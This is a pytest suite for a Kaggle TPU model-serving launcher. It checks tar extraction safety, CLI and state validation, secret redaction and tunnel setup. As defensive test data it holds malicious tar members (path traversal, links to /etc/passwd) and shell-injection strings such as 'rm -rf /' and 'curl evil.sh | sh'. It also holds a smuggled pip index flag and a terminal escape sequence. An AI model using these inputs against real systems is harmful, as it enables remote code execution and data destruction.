"""Phase 6 deployment tests: `kaggle/launch.py`, `kaggle/serve_kaggle.py`, and E2E `harness_serve.py`."""

from __future__ import annotations

import ast
import base64
import collections
import hashlib
import importlib.util
import io
import json
import stat
import subprocess
import sys
import tarfile
import threading
import time
import urllib.error
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent


def _load_script_module(name: str, path: Path) -> Any:
    """Import scripts from `kaggle/` without creating `kaggle/__init__.py` (avoids PyPI `kaggle` shadowing)."""
    spec = importlib.util.spec_from_file_location(name, str(path))
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


launch = _load_script_module("_qwen38_launch", REPO_ROOT / "kaggle" / "launch.py")
serve_kaggle = _load_script_module("_qwen38_serve_kaggle", REPO_ROOT / "kaggle" / "serve_kaggle.py")


def _make_tar_b64(members: list[tuple[tarfile.TarInfo, bytes | None]]) -> str:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for ti, data in members:
            if data is not None:
                ti.size = len(data)
                tf.addfile(ti, io.BytesIO(data))
            else:
                tf.addfile(ti)
    return base64.b64encode(buf.getvalue()).decode("ascii")


# ---------------------------------------------------------------------------
# Packaging, Tar Safety & CLI Hygiene (`kaggle/launch.py`)
# ---------------------------------------------------------------------------


def test_no_kaggle_init_py_and_stdlib_only_imports() -> None:
    """`kaggle/__init__.py` must NOT exist, and both Kaggle scripts stay strictly stdlib-only at import."""
    assert not (REPO_ROOT / "kaggle" / "__init__.py").exists()
    for script_path in (REPO_ROOT / "kaggle" / "launch.py", REPO_ROOT / "kaggle" / "serve_kaggle.py"):
        tree = ast.parse(script_path.read_text(encoding="utf-8"), filename=str(script_path))
        top_imports: set[str] = set()
        for node in tree.body:
            if isinstance(node, ast.Import):
                top_imports.update(a.name.split(".")[0] for a in node.names)
            elif isinstance(node, ast.ImportFrom) and node.module:
                top_imports.add(node.module.split(".")[0])
        forbidden = {"jax", "numpy", "torch", "transformers", "engine", "server", "kaggle"}
        assert not (top_imports & forbidden), f"{script_path.name} has forbidden top-level imports: {top_imports & forbidden}"


def test_launch_packaging_deterministic_and_syntax() -> None:
    """Verify deterministic ENGINE_B64, `< 500 KB` script cap, backslash repr safety, and `ast.parse`."""
    b64_a = launch.build_engine_b64(REPO_ROOT)
    b64_b = launch.build_engine_b64(REPO_ROOT)
    assert b64_a == b64_b

    cfg = {
        "mode": "serve",
        "weights_dataset": "rahim3/qwen3-8-27b-bf16",
        "precision": "w8a16",
        "kv_dtype": "bf16",
        "max_len": 262144,
        "streams": 3,
        "mtp": 3,
        "api_key": "sk-test-\\1-backslash",
        "ntfy_topic": "q38-0123456789abcdef0123456789abcdef",
    }
    rendered = launch.render_kernel_script(cfg, kernel_src=REPO_ROOT / "kaggle" / "serve_kaggle.py", repo_root=REPO_ROOT)
    assert len(rendered.encode("utf-8")) < launch.MAX_SCRIPT_BYTES
    assert repr("sk-test-\\1-backslash") in rendered
    ast.parse(rendered)


def test_extract_engine_bundle_safe_and_rejects_malicious_archives(tmp_path: Path) -> None:
    """Verify extraction cleans stale files, checks required entrypoints, and blocks all unsafe tar types."""
    b64_ok = launch.build_engine_b64(REPO_ROOT)
    app_dir = tmp_path / "app"
    app_dir.mkdir()
    stale = app_dir / "stale.py"
    stale.write_text("# stale", encoding="utf-8")

    extracted = serve_kaggle.extract_engine_bundle(b64_ok, app_dir)
    assert not stale.exists()
    assert stat.S_IMODE(extracted.stat().st_mode) == 0o700
    assert (extracted / "engine" / "__init__.py").is_file()
    assert (extracted / "server" / "__init__.py").is_file()
    assert (extracted / "qwen38_kaggle_worker.py").is_file()

    # Path traversal
    ti_trav = tarfile.TarInfo(name="../escape.py")
    with pytest.raises(ValueError, match="Unsafe tar member path"):
        serve_kaggle.extract_engine_bundle(_make_tar_b64([(ti_trav, b"evil")]), tmp_path / "bad_trav")

    # Absolute path
    ti_abs = tarfile.TarInfo(name="/etc/evil.py")
    with pytest.raises(ValueError, match="Unsafe tar member path"):
        serve_kaggle.extract_engine_bundle(_make_tar_b64([(ti_abs, b"evil")]), tmp_path / "bad_abs")

    # Symlink
    ti_sym = tarfile.TarInfo(name="link")
    ti_sym.type = tarfile.SYMTYPE
    ti_sym.linkname = "/etc/passwd"
    with pytest.raises(ValueError, match="Unsafe tar member type"):
        serve_kaggle.extract_engine_bundle(_make_tar_b64([(ti_sym, None)]), tmp_path / "bad_sym")

    # Hardlink
    ti_lnk = tarfile.TarInfo(name="hardlink")
    ti_lnk.type = tarfile.LNKTYPE
    ti_lnk.linkname = "/etc/passwd"
    with pytest.raises(ValueError, match="Unsafe tar member type"):
        serve_kaggle.extract_engine_bundle(_make_tar_b64([(ti_lnk, None)]), tmp_path / "bad_lnk")

    # FIFO
    ti_fifo = tarfile.TarInfo(name="fifo")
    ti_fifo.type = tarfile.FIFOTYPE
    with pytest.raises(ValueError, match="Unsafe tar member type"):
        serve_kaggle.extract_engine_bundle(_make_tar_b64([(ti_fifo, None)]), tmp_path / "bad_fifo")

    # Missing required entrypoint
    ti_only = tarfile.TarInfo(name="engine/__init__.py")
    with pytest.raises(ValueError, match="missing required file"):
        serve_kaggle.extract_engine_bundle(_make_tar_b64([(ti_only, b"")]), tmp_path / "bad_missing")

    # Oversized unpacked payload (zip-bomb defense)
    ti_big = tarfile.TarInfo(name="engine/huge.py")
    with pytest.raises(ValueError, match="exceeds limit"):
        serve_kaggle.extract_engine_bundle(
            _make_tar_b64([(ti_big, b"0" * (serve_kaggle.MAX_BUNDLE_UNPACKED_BYTES + 1))]),
            tmp_path / "bad_big",
        )


def test_launch_dry_run_sets_flag_perms_and_arg_validation(tmp_path: Path) -> None:
    """Verify serve & build-cache --dry-run, `0o600` staged script, `--sets`, and slug/dataset validation."""
    out_serve = tmp_path / "dry_serve"
    assert (
        launch.main(
            [
                "serve",
                "--user",
                "tixiano",
                "--precision",
                "w8a16",
                "--kv-dtype",
                "int8",
                "--streams",
                "3",
                "--sets",
                "5",
                "--mtp",
                "3",
                "--cache-dataset",
                "tixiano/qwen38-cache",
                "--dry-run",
                str(out_serve),
            ]
        )
        == 0
    )
    meta = json.loads((out_serve / "kernel-metadata.json").read_text(encoding="utf-8"))
    assert meta["id"] == "tixiano/qwen38-tpu-serve"
    assert meta["is_private"] == "true" and meta["enable_tpu"] == "true" and meta["enable_gpu"] == "false"
    assert meta["model_sources"] == [launch.DEFAULT_WEIGHTS_MODEL]
    assert meta["dataset_sources"] == ["tixiano/qwen38-cache"]
    staged = out_serve / "serve_kaggle.py"
    assert staged.stat().st_size < launch.MAX_SCRIPT_BYTES
    assert stat.S_IMODE(staged.stat().st_mode) == 0o600
    assert "'sets': 5" in staged.read_text(encoding="utf-8")

    # --weights-dataset override switches weights from model_sources to dataset_sources
    out_ds = tmp_path / "dry_ds"
    assert (
        launch.main(
            [
                "serve",
                "--user",
                "tixiano",
                "--weights-dataset",
                "owner/custom-weights",
                "--dry-run",
                str(out_ds),
            ]
        )
        == 0
    )
    meta_ds = json.loads((out_ds / "kernel-metadata.json").read_text(encoding="utf-8"))
    assert meta_ds["model_sources"] == []
    assert meta_ds["dataset_sources"] == ["owner/custom-weights"]

    out_cache = tmp_path / "dry_cache"
    assert launch.main(["build-cache", "--user", "tixiano", "--mtp", "0", "--dry-run", str(out_cache)]) == 0
    meta_c = json.loads((out_cache / "kernel-metadata.json").read_text(encoding="utf-8"))
    assert meta_c["code_file"] == "build_cache_kaggle.py"
    assert meta_c["model_sources"] == [launch.DEFAULT_WEIGHTS_MODEL]
    assert meta_c["dataset_sources"] == []
    assert "'api_key': ''" in (out_cache / "build_cache_kaggle.py").read_text(encoding="utf-8")

    for bad_argv in (
        ["serve", "--max-len", "1000", "--dry-run", str(tmp_path / "b1")],
        ["serve", "--user", "../evil", "--dry-run", str(tmp_path / "b2")],
        ["serve", "--slug", "bad/slug", "--dry-run", str(tmp_path / "b3")],
        ["serve", "--weights-dataset", "no-slash", "--dry-run", str(tmp_path / "b4")],
        ["serve", "--weights-model", "only/two", "--dry-run", str(tmp_path / "b4m")],
        ["serve", "--cache-dataset", "a/b/c", "--dry-run", str(tmp_path / "b5")],
        ["serve", "--streams", "4", "--sets", "2", "--dry-run", str(tmp_path / "b6")],
    ):
        with pytest.raises(SystemExit):
            launch.main(bad_argv)


def test_launch_state_perms_and_corruption_handling(tmp_path: Path) -> None:
    """Verify atomic `0o600` state persistence and validation of corrupt or malformed state files."""
    st_path = tmp_path / ".qwen38-tpu-engine.json"
    launch.save_state(
        {"kernel": "tixiano/qwen38-tpu-serve", "topic": "q38-0123456789abcdef", "api_key": "sk-local"},
        st_path,
    )
    assert stat.S_IMODE(st_path.stat().st_mode) == 0o600
    assert launch.load_state(st_path)["api_key"] == "sk-local"

    with pytest.raises(SystemExit, match="No launch state"):
        launch.load_state(tmp_path / "missing.json")

    bad_json = tmp_path / "corrupt.json"
    bad_json.write_text("{broken", encoding="utf-8")
    with pytest.raises(SystemExit, match="Corrupt"):
        launch.load_state(bad_json)

    bad_kernel = tmp_path / "bad_kernel.json"
    bad_kernel.write_text(json.dumps({"kernel": "--flag", "topic": "q38-0123456789abcdef"}), encoding="utf-8")
    with pytest.raises(SystemExit, match="valid 'kernel'"):
        launch.load_state(bad_kernel)

    bad_topic = tmp_path / "bad_topic.json"
    bad_topic.write_text(json.dumps({"kernel": "tixiano/qwen38", "topic": "../bad"}), encoding="utf-8")
    with pytest.raises(SystemExit, match="valid 'topic'"):
        launch.load_state(bad_topic)


def test_launch_status_parsing_banner_and_terminal_sanitization(capsys: pytest.CaptureFixture[str]) -> None:
    """Verify status parser, READY banner shell-injection defense, reserved subdomains & ANSI stripping."""
    assert launch.parse_kernel_status('tixiano/qwen38-tpu-serve has status "running"') == "RUNNING"
    assert launch.parse_kernel_status('tixiano/qwen38-tpu-serve has status "KernelWorkerStatus.QUEUED"') == "QUEUED"
    assert launch.parse_kernel_status("tixiano/qwen38-tpu-serve has status KernelWorkerStatus.COMPLETE") == "COMPLETE"

    # Valid READY banner
    banner_ok = launch.format_ready_banner(
        {"endpoint": "https://fast-fox-123.trycloudflare.com", "model": "qwen3.8-27b", "max_model_len": 262144},
        "sk-local-secret",
    )
    assert "sk-local-secret" in banner_ok and "ANTHROPIC_BASE_URL=https://fast-fox-123.trycloudflare.com" in banner_ok

    # Shell injection via endpoint, model, or max_model_len must suppress copy-paste export commands
    for bad_ev in (
        {"endpoint": "https://evil.com; rm -rf /", "model": "qwen3.8-27b", "max_model_len": 262144},
        {"endpoint": "https://api.trycloudflare.com", "model": "qwen3.8-27b", "max_model_len": 262144},
        {"endpoint": "https://update.trycloudflare.com", "model": "qwen3.8-27b", "max_model_len": 262144},
        {"endpoint": "https://fast-fox.trycloudflare.com/evil", "model": "qwen3.8-27b", "max_model_len": 262144},
        {"endpoint": "https://fast-fox.trycloudflare.com", "model": "qwen; curl evil.sh | sh", "max_model_len": 262144},
        {"endpoint": "https://fast-fox.trycloudflare.com", "model": "qwen3.8-27b", "max_model_len": "262144; id"},
        {"endpoint": "https://fast-fox.trycloudflare.com", "model": "qwen3.8-27b", "max_model_len": True},
    ):
        banner = launch.format_ready_banner(bad_ev, "sk-local")
        assert "ANTHROPIC_BASE_URL=" not in banner, f"Unsafe banner emitted for {bad_ev!r}:\n{banner}"

    # ANSI CSI & OSC terminal escape sequences stripped by render_event
    launch.render_event(
        {
            "phase": "failed",
            "step": "boot\x1b[31mRED\x1b[0m",
            "tail": "hello\x1b]52;c;ZXZpbA==\x07world\x07",
        }
    )
    launch.render_event({"phase": "tunnel-url", "endpoint": "https://api.trycloudflare.com/tunnel"})
    out = capsys.readouterr().out
    assert "\x1b" not in out and "\x07" not in out
    assert "helloworld" in out
    assert "<unverified:" in out


def test_launch_ntfy_caps_watch_drain_status_and_stop(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Verify ntfy 1 MiB cap, safe parsing, watch terminal drain, status ready re-surfacing, and stop rc."""

    class _FakeResp:
        def __init__(self, data: bytes) -> None:
            self._bio = io.BytesIO(data)

        def read(self, n: int = -1) -> bytes:
            return self._bio.read(n)

        def __enter__(self) -> _FakeResp:
            return self

        def __exit__(self, *_: Any) -> None:
            return None

    lines = [
        json.dumps([1, 2, 3]),  # non-dict line ignored safely
        json.dumps({"event": "message", "id": "m1", "time": "bad-ts", "message": json.dumps({"phase": "install"})}),
        json.dumps({"event": "message", "id": "m1", "time": 200, "message": json.dumps({"phase": "dup"})}),
        json.dumps({"event": "message", "id": "m2", "time": 205, "message": json.dumps({"phase": "installed"})}),
    ]
    payload = ("\n".join(lines) + "\n").encode("utf-8")
    monkeypatch.setattr(launch.urllib.request, "urlopen", lambda url, timeout=15: _FakeResp(payload))
    seen: collections.OrderedDict[str, None] = collections.OrderedDict()
    evs = launch.read_ntfy_events("q38-0123456789abcdef", 100, seen)
    assert [(ts, e["phase"]) for ts, e in evs] == [(100, "install"), (205, "installed")]

    # Oversized ntfy body truncated cleanly at MAX_NTFY_BYTES without OOM
    giant = b"x" * (launch.MAX_NTFY_BYTES + 1024)
    monkeypatch.setattr(launch.urllib.request, "urlopen", lambda url, timeout=15: _FakeResp(giant))
    assert launch.read_ntfy_events("q38-0123456789abcdef", 100, seen) == []

    # watch_kernel drains final failed event when kernel status hits ERROR
    poll_calls = [0]

    def _fake_read_watch(topic: str, since: int, seen_ids: Any) -> list[tuple[int, dict[str, Any]]]:
        poll_calls[0] += 1
        if poll_calls[0] == 1:
            return []
        return [(300, {"phase": "failed", "step": "worker", "tail": "OOM on chip 0"})]

    monkeypatch.setattr(launch, "read_ntfy_events", _fake_read_watch)
    monkeypatch.setattr(
        launch,
        "run_kaggle",
        lambda *a, **kw: subprocess.CompletedProcess(list(a), 0, 'u/k has status "ERROR"', ""),
    )
    launch.watch_kernel("u/k", "q38-0123456789abcdef", local_api_key="sk-x", initial_since=100)
    watch_out = capsys.readouterr().out
    assert "OOM on chip 0" in watch_out and "ERROR" in watch_out

    # cmd_status re-surfaces scrolled-off READY banner without duplicating when followed
    st_file = tmp_path / "state.json"
    launch.save_state(
        {"kernel": "tixiano/qwen38-tpu-serve", "topic": "q38-0123456789abcdef", "api_key": "sk-k", "mode": "serve"},
        st_file,
    )
    monkeypatch.setattr(launch, "STATE_FILE", st_file)
    ready_ev = (100, {"phase": "ready", "endpoint": "https://good-one.trycloudflare.com", "model": "qwen3.8-27b", "max_model_len": 262144})
    hb_evs = [(110 + i, {"phase": "heartbeat", "up_min": i, "requests": i, "endpoint": "https://good-one.trycloudflare.com"}) for i in range(12)]
    monkeypatch.setattr(launch, "read_ntfy_events", lambda topic, since, seen_ids: [ready_ev, *hb_evs])
    monkeypatch.setattr(
        launch,
        "run_kaggle",
        lambda *a, **kw: subprocess.CompletedProcess(list(a), 0, 'tixiano/qwen38-tpu-serve has status "RUNNING"', ""),
    )
    launch.cmd_status(SimpleNamespace(follow=False))
    status_out = capsys.readouterr().out
    assert status_out.count("YOUR QWEN3.8 TPU v5e-8 ENDPOINT IS LIVE") == 1
    assert "sk-k" in status_out

    # cmd_stop must exit non-zero if kaggle delete fails
    monkeypatch.setattr(
        launch,
        "run_kaggle",
        lambda *a, **kw: subprocess.CompletedProcess(list(a), 1, "", "403 Forbidden"),
    )
    with pytest.raises(SystemExit, match="Failed to stop kernel"):
        launch.cmd_stop(SimpleNamespace())


# ---------------------------------------------------------------------------
# Runtime Bootstrap, Security & Tunnel Tests (`kaggle/serve_kaggle.py`)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("overrides", "match"),
    [
        ({"mode": "invalid"}, "mode"),
        ({"precision": "fp4"}, "precision"),
        ({"kv_dtype": "fp8"}, "kv_dtype"),
        ({"gdn_backend": "triton"}, "gdn_backend"),
        ({"gdn_chunk_prec": "low"}, "gdn_chunk_prec"),
        ({"gdn_rec_prec": "fp16"}, "gdn_rec_prec"),
        ({"reasoning_effort_default": "ultra"}, "reasoning_effort_default"),
        ({"mtp": 2}, "mtp"),
        ({"max_len": 1000}, "max_len"),
        ({"streams": 0}, "streams"),
        ({"keepalive_min": 600}, "keepalive_min"),
        ({"port": 70000}, "port"),
        ({"max_queue": 0}, "max_queue"),
        ({"hbm_margin_gb": -0.5}, "hbm_margin_gb"),
        ({"prefill_buckets": []}, "prefill_buckets"),
        ({"prefill_buckets": [512, 300000]}, "prefill_buckets"),
        ({"served_model_name": "   "}, "served_model_name"),
        ({"cloudflared_sha256": "not-hex"}, "cloudflared_sha256"),
    ],
)
def test_serve_kaggle_resolve_cfg_rejects_invalid_values(overrides: dict[str, Any], match: str) -> None:
    with pytest.raises(ValueError, match=match):
        serve_kaggle.resolve_cfg(overrides)


def test_serve_kaggle_preflight_datasets_and_eos_parsing(tmp_path: Path) -> None:
    """Verify TPU check parser, confined dataset discovery, nested weights lookup, and EOS parsing."""
    assert serve_kaggle.parse_tpu_check_output("TPU_CHECK 8 tpu 16896000000 TPU v5 lite")[0] == "ok"
    assert serve_kaggle.parse_tpu_check_output("TPU_CHECK 8 tpu 8000000000 TPU small")[0] == "fail"
    assert serve_kaggle.parse_tpu_check_output("TPU_CHECK 1 cpu -1 cpu")[0] == "fail"
    assert serve_kaggle.parse_tpu_check_output("TPU_CHECK 0 none -1 No jellyfish device found")[0] == "fail"
    assert serve_kaggle.parse_tpu_check_output("TPU_CHECK 0 none -1 ImportError: foo")[0] == "inconclusive"

    inp = tmp_path / "kaggle_input"
    w_nested = inp / "datasets" / "rahim3" / "qwen3-8-27b-bf16" / "weights"
    w_nested.mkdir(parents=True)
    (w_nested / "config.json").write_text(json.dumps({"eos_token_id": [151645, 151643]}), encoding="utf-8")
    (w_nested / "model-00001.safetensors").write_bytes(b"0")

    # Reject path traversal and glob metacharacters in dataset names
    assert serve_kaggle.find_dataset_mount("../etc", input_roots=(inp / "datasets", inp)) is None
    assert serve_kaggle.find_dataset_mount("rahim3/qwen*", input_roots=(inp / "datasets", inp)) is None

    cfg = serve_kaggle.resolve_cfg({"mode": "serve", "weights_dataset": "rahim3/qwen3-8-27b-bf16"})
    assert serve_kaggle.find_weights_dir(cfg, input_roots=(inp / "datasets", inp)) == w_nested

    # Kaggle Model mount discovery (case-insensitive framework + owner/model/fw/var/version)
    m_root = inp / "models" / "ugvfpdcuwfnh" / "qwen3-8-27b" / "Transformers" / "transformers-bf16" / "1"
    m_root.mkdir(parents=True)
    (m_root / "config.json").write_text("{}", encoding="utf-8")
    (m_root / "model.safetensors.index.json").write_text("{}", encoding="utf-8")
    assert serve_kaggle.find_model_mount("../evil/a/b/1", input_roots=(inp / "models", inp)) is None
    cfg_m = serve_kaggle.resolve_cfg(
        {"mode": "serve", "weights_dataset": "", "weights_model": "ugvfpdcuwfnh/qwen3-8-27b/transformers/transformers-bf16/1"}
    )
    assert serve_kaggle.find_weights_dir(cfg_m, input_roots=(inp / "models", inp / "datasets", inp)) == m_root

    class _MiniTok:
        def token_to_id(self, s: str) -> int | None:
            return {"<|im_end|>": 151645, "<|endoftext|>": 151643}.get(s)

    assert serve_kaggle.parse_eos_token_ids(w_nested, _MiniTok()) == [151643, 151645]
    (w_nested / "generation_config.json").write_text(json.dumps({"eos_token_id": 99}), encoding="utf-8")
    assert serve_kaggle.parse_eos_token_ids(w_nested, _MiniTok()) == [99, 151643, 151645]


def test_serve_kaggle_manifest_pinning_uv_retry_and_pip_fallback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify manifest matching, PEP 440 pinning, uv retry without `--exclude-newer`, and pinned pip fallback."""
    cfg = serve_kaggle.resolve_cfg({"mode": "serve", "streams": 3})
    manifest = {
        "built": "2026-12-13",
        "packages": {"jax": "0.10.2", "libtpu": "0.0.42.1"},
        "precision": "w8a16",
        "kv_dtype": "bf16",
        "max_len": 262144,
        "mtp": 3,
        "gdn_backend": "xla",
        "gdn_chunk_prec": "highest",
        "gdn_rec_prec": "f32",
        "prefill_buckets": [64, 128, 256, 512, 1024],
        "compiled_batch_sizes": [1, 2, 3],
    }
    ok, reasons = serve_kaggle.manifest_matches(manifest, cfg)
    assert ok and not reasons

    # Empty or missing compiled_batch_sizes must fail manifest_matches (P0-3)
    ok_empty, reasons_empty = serve_kaggle.manifest_matches({**manifest, "compiled_batch_sizes": []}, cfg)
    assert not ok_empty and any("compiled_batch_sizes" in r for r in reasons_empty)

    uv_args = serve_kaggle.build_uv_install_args("/tmp/venv/bin/python", cfg, manifest)
    assert "libtpu==0.0.42.1" in uv_args and "--exclude-newer" in uv_args and "jinja2>=3.1.6,<4" in uv_args
    assert not any("torch" in a or "transformers" in a for a in uv_args)

    # Invalid PEP 440 manifest values fall back to cfg defaults (no flag injection)
    specs_safe, _ = serve_kaggle.resolve_install_specs(cfg, {"packages": {"jax": "--extra-index-url evil"}})
    assert "jax[tpu]==0.10.2" in specs_safe

    # uv-install fails with --exclude-newer -> retries without --exclude-newer keeping exact pins
    calls: list[tuple[str, list[str]]] = []

    def _fake_run_retry(cmd: list[str], tag: str, *, verbose: bool = False, timeout: float = 600.0) -> int:
        calls.append((tag, list(cmd)))
        return 1 if tag == "uv-install" else 0

    monkeypatch.setattr(serve_kaggle, "_find_or_install_uv", lambda verbose: ["/usr/bin/uv"])
    monkeypatch.setattr(serve_kaggle, "_run_cmd", _fake_run_retry)
    py_bin = serve_kaggle.install_pure_venv(tmp_path / "venv1", cfg, manifest)
    assert py_bin == tmp_path / "venv1" / "bin" / "python"
    assert [tag for tag, _ in calls] == ["uv-venv", "uv-install", "uv-install-retry"]
    assert "--exclude-newer" not in calls[2][1] and "libtpu==0.0.42.1" in calls[2][1]

    # Both uv attempts fail -> stdlib venv + manifest-pinned pip fallback
    calls.clear()

    def _fake_run_pip(cmd: list[str], tag: str, *, verbose: bool = False, timeout: float = 600.0) -> int:
        calls.append((tag, list(cmd)))
        return 1 if tag in ("uv-install", "uv-install-retry") else 0

    monkeypatch.setattr(serve_kaggle, "_run_cmd", _fake_run_pip)
    serve_kaggle.install_pure_venv(tmp_path / "venv2", cfg, manifest)
    assert [tag for tag, _ in calls] == ["uv-venv", "uv-install", "uv-install-retry", "stdlib-venv", "pip-install"]
    assert "libtpu==0.0.42.1" in calls[-1][1] and "jax[tpu]==0.10.2" in calls[-1][1]


def test_serve_kaggle_env_runtime_cfg_and_ntfy_redaction(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify worker env hygiene, `0o600` runtime_cfg.json, and literal `api_key` scrubbing in `publish_event`."""
    w_env = serve_kaggle.build_worker_env(
        tmp_path / "app",
        tmp_path / "jax_cache",
        12345.5,
        base_env={"TPU_LIBRARY_PATH": "/stale/libtpu.so", "PATH": "/usr/bin"},
    )
    assert "TPU_LIBRARY_PATH" not in w_env
    assert w_env["JAX_COMPILATION_CACHE_DIR"] == str(tmp_path / "jax_cache")
    assert w_env["JAX_PERSISTENT_CACHE_MIN_COMPILE_TIME_SECS"] == "0"
    assert w_env["JAX_PERSISTENT_CACHE_MIN_ENTRY_SIZE_BYTES"] == "-1"
    assert w_env["QWEN38_T0"] == "12345.500"

    cfg = serve_kaggle.resolve_cfg({"mode": "serve", "api_key": "sk-TOP-SECRET-VALUE", "ntfy_topic": "q38-testtopic"})
    rcfg_path = tmp_path / "runtime_cfg.json"
    serve_kaggle.write_runtime_cfg(cfg, rcfg_path)
    assert stat.S_IMODE(rcfg_path.stat().st_mode) == 0o600

    captured_ntfy: list[dict[str, Any]] = []

    class _FakeResp:
        def __enter__(self) -> _FakeResp:
            return self

        def __exit__(self, *_: Any) -> None:
            return None

    monkeypatch.setattr(
        serve_kaggle.urllib.request,
        "urlopen",
        lambda req, timeout=10: (captured_ntfy.append(json.loads(req.data.decode("utf-8"))), _FakeResp())[1],
    )
    serve_kaggle.publish_event(
        cfg,
        "failed",
        api_key="sk-TOP-SECRET-VALUE",
        tail="Error authenticating bearer sk-TOP-SECRET-VALUE " + ("x" * 4000),
    )
    assert len(captured_ntfy) == 1
    raw_msg = captured_ntfy[0]["message"]
    assert "sk-TOP-SECRET-VALUE" not in raw_msg
    msg_obj = json.loads(raw_msg)
    assert "api_key" not in msg_obj
    assert len(msg_obj["tail"]) == serve_kaggle._MAX_NTFY_TAIL_CHARS


def test_serve_kaggle_cache_bundle_and_finish_build_cache(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify `copy_cache_bundle`, `prepare_jax_cache`, `_compiled_batch_sizes_of`, and `_finish_build_cache`."""
    exp_d = tmp_path / "exported"
    jc_d = tmp_path / "jax_cache"
    exp_d.mkdir()
    jc_d.mkdir()
    (exp_d / "prog.jaxexp").write_bytes(b"1234")
    (jc_d / "entry").write_bytes(b"5678")
    cf_bin = tmp_path / "cloudflared"
    cf_bin.write_bytes(b"\x7fELFfake")
    expected_cf_sha = hashlib.sha256(b"\x7fELFfake").hexdigest()

    # `_compiled_batch_sizes_of` reads real decode_block_rows even when --mtp 0 and HBM capped B=1..2
    fake_eng = SimpleNamespace(
        has_mtp=False,
        _programs={("decode_block_rows", 1): object(), ("decode_block_rows", 2): object(), ("prefill", 64): object()},
    )
    assert serve_kaggle._compiled_batch_sizes_of(fake_eng, None) == [1, 2]

    # `_finish_build_cache` writes manifest with real compiled_batch_sizes & cloudflared_sha256
    fake_aot = SimpleNamespace(
        STORE=SimpleNamespace(stats={"exported": 10, "failed": 0, "traced": 0}, tag="tag123"),
        summary=lambda: "exported=10 failed=0 traced=0",
    )
    stopped = [False]
    fake_sched = SimpleNamespace(eng=fake_eng, stop=lambda timeout=30.0: stopped.__setitem__(0, True))
    cfg = serve_kaggle.resolve_cfg({"mode": "build-cache", "streams": 3, "mtp": 0})
    monkeypatch.setattr(serve_kaggle, "publish_event", lambda *a, **kw: None)

    rc = serve_kaggle._finish_build_cache(cfg, fake_aot, None, exp_d, jc_d, cf_bin, tmp_path / "working", fake_sched)
    assert rc == 0 and stopped[0]
    out_bundle = tmp_path / "working" / "cache_bundle"
    mf = json.loads((out_bundle / "manifest.json").read_text(encoding="utf-8"))
    assert mf["compiled_batch_sizes"] == [1, 2]
    assert mf["cloudflared_sha256"] == expected_cf_sha
    assert "api_key" not in mf

    # `_finish_build_cache` fails if traced != 0 or jax_cache empty
    bad_aot = SimpleNamespace(
        STORE=SimpleNamespace(stats={"exported": 10, "failed": 0, "traced": 2}, tag="tag123"),
        summary=lambda: "exported=10 traced=2",
    )
    with pytest.raises(SystemExit):
        serve_kaggle._finish_build_cache(cfg, bad_aot, None, exp_d, jc_d, cf_bin, tmp_path / "w2", fake_sched)
    empty_jc = tmp_path / "empty_jc"
    empty_jc.mkdir()
    with pytest.raises(SystemExit):
        serve_kaggle._finish_build_cache(cfg, fake_aot, None, exp_d, empty_jc, cf_bin, tmp_path / "w3", fake_sched)

    # copy_cache_bundle budget & prepare_jax_cache serve vs build-cache
    with pytest.raises(RuntimeError, match="exceeds budget"):
        serve_kaggle.copy_cache_bundle(exp_d, jc_d, None, mf, tmp_path / "working" / "too_big", max_bytes=4)
    dest_jc = tmp_path / "tmp_jc"
    assert serve_kaggle.prepare_jax_cache("serve", out_bundle, dest_jc) is True
    assert (dest_jc / "entry").read_bytes() == b"5678"
    assert serve_kaggle.prepare_jax_cache("build-cache", out_bundle, dest_jc) is False
    assert not (dest_jc / "entry").exists()


def test_serve_kaggle_ensure_cloudflared_security(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Verify HTTPS-only enforcement, downgrade redirect block, size cap, SHA-256 check, and corrupt unlink."""
    # Non-HTTPS URL rejected immediately
    assert serve_kaggle.ensure_cloudflared(tmp_path / "cf0", None, download_url="http://example.com/cf") is None

    # Redirect handler blocks HTTPS -> HTTP downgrade
    handler = serve_kaggle._HttpsOnlyRedirectHandler()
    with pytest.raises(urllib.error.URLError, match="non-HTTPS"):
        handler.redirect_request(None, None, 302, "Found", {}, "http://downgrade.example/cf")

    # Corrupt existing binary is unlinked before download; SHA-256 mismatch rejects downloaded binary
    good_elf = b"\x7fELF-mock-binary"
    good_sha = hashlib.sha256(good_elf).hexdigest()
    bad_sha = "0" * 64

    class _FakeOpener:
        def __init__(self, payload: bytes) -> None:
            self._payload = payload

        def open(self, url: str, timeout: float = 60) -> Any:
            bio = io.BytesIO(self._payload)

            class _R:
                def read(self, n: int = -1) -> bytes:
                    return bio.read(n)

                def __enter__(self) -> _R:
                    return self

                def __exit__(self, *_: Any) -> None:
                    return None

            return _R()

    monkeypatch.setattr(serve_kaggle.subprocess, "run", lambda *a, **kw: subprocess.CompletedProcess(list(a), 0, "ok", ""))
    monkeypatch.setattr(serve_kaggle.urllib.request, "build_opener", lambda *a: _FakeOpener(good_elf))

    dest = tmp_path / "cloudflared"
    dest.write_bytes(b"NOT-ELF")
    assert serve_kaggle.ensure_cloudflared(dest, None, expected_sha256=bad_sha) is None
    assert not dest.exists()  # corrupt file unlinked & mismatched download rejected

    res = serve_kaggle.ensure_cloudflared(dest, None, expected_sha256=good_sha)
    assert res == dest and dest.read_bytes() == good_elf

    # Download exceeding MAX_CLOUDFLARED_BYTES rejected cleanly
    monkeypatch.setattr(serve_kaggle, "MAX_CLOUDFLARED_BYTES", 8)
    assert serve_kaggle.ensure_cloudflared(tmp_path / "cf_big", None) is None


def test_serve_kaggle_tunnel_manager_lifecycle_and_probe_heal(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Verify reserved-subdomain rejection, HTTP/2 fallback, non-clobbering probe_and_heal, and clean stop."""
